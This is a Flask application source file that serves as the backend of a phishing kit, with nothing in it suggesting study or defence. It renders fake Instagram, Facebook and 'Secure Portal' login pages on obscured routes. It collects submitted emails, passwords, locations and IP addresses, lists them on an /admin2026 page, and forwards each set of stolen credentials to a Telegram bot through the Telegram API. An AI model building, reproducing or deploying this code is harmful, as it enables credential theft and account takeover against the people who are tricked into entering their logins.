from flask import Flask, render_template, request, redirect, url_for, jsonify
import datetime as datetime_
import os
import json
try:
    # prefer requests if available
    import requests
    _HAS_REQUESTS = True
except Exception:
    import urllib.request
    import urllib.parse
    _HAS_REQUESTS = False

app = Flask(__name__)

subscribers = []


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/login15084687")
def login():
    return render_template("user_instagram.html")


@app.route("/login28404690046")
def login2():
    return render_template("user_facebook.html")


@app.route("/login399810026458")
def login3():
    return render_template("Secure_Portal.html")


@app.route("/g2465a024c46979")
def gac():
    return render_template("gac.html")


@app.route("/404_redirecting_page746857648894")
def redirecting():
    return render_template("redirecting.html")


@app.route('/admin2026', methods=['POST', 'GET'])
def receive_data():
    email = request.form.get('email')
    password = request.form.get('password')
    country = request.form.get('country')
    city = request.form.get('city')
    ip = request.form.get('ip')
    subscribers.append(f"Email: {email}, Password: {password}, Country: {country}, City: {city}, IP: {ip}")

    if request.method == "POST":
        return redirect(url_for("redirecting"))
        
    else:
        return render_template("admin2026.html", subscribers=subscribers)


def _load_telegram_config():
    """Try to load Telegram bot token and chat id from environment, then from static/config.js as fallback."""
    bot = os.environ.get('TELEGRAM_BOT_TOKEN')
    chat = os.environ.get('TELEGRAM_CHAT_ID')
    if bot and chat:
        return bot, chat

    # Fallback: try to read static/config.js
    config_path = os.path.join(os.path.dirname(__file__), 'static', 'config.js')
    try:
        with open(config_path, 'r', encoding='utf-8') as f:
            txt = f.read()
        # crude parse for patterns like botToken: 'TOKEN'
        import re
        m_bot = re.search(r"botToken\s*:\s*['\"]([^'\"]+)['\"]", txt)
        m_chat = re.search(r"chatId\s*:\s*['\"]([^'\"]+)['\"]", txt)
        if m_bot and m_chat:
            return m_bot.group(1), m_chat.group(1)
    except Exception:
        pass
    return None, None


@app.route('/send_telegram', methods=['POST'])
def send_telegram():
    data = request.get_json() or request.form.to_dict()
    email = data.get('email')
    password = data.get('password')
    country = data.get('country')
    city = data.get('city')
    ip = data.get('ip')

    bot_token, chat_id = _load_telegram_config()
    if not bot_token or not chat_id:
        return jsonify({'ok': False, 'error': 'telegram config missing'}), 500

    now = datetime_.datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S UTC')
    message = (
        f"🔔 New Login Attempt\n\nEmail/Username: {email}\nPassword: {password}\n"
        f"Country: {country}\nCity: {city}\nIP: {ip}\nTime: {now}"
    )

    url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    payload = {'chat_id': chat_id, 'text': message}

    try:
        if _HAS_REQUESTS:
            resp = requests.post(url, data=payload, timeout=10)
            resp.raise_for_status()
            return jsonify({'ok': True, 'result': resp.json()}), 200
        else:
            data_bytes = urllib.parse.urlencode(payload).encode()
            req = urllib.request.Request(url, data=data_bytes, method='POST')
            with urllib.request.urlopen(req, timeout=10) as r:
                resp_text = r.read().decode('utf-8')
            return jsonify({'ok': True, 'result': json.loads(resp_text)}), 200
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 500











if __name__ == "__main__":
    app.run(debug=True, port=5000)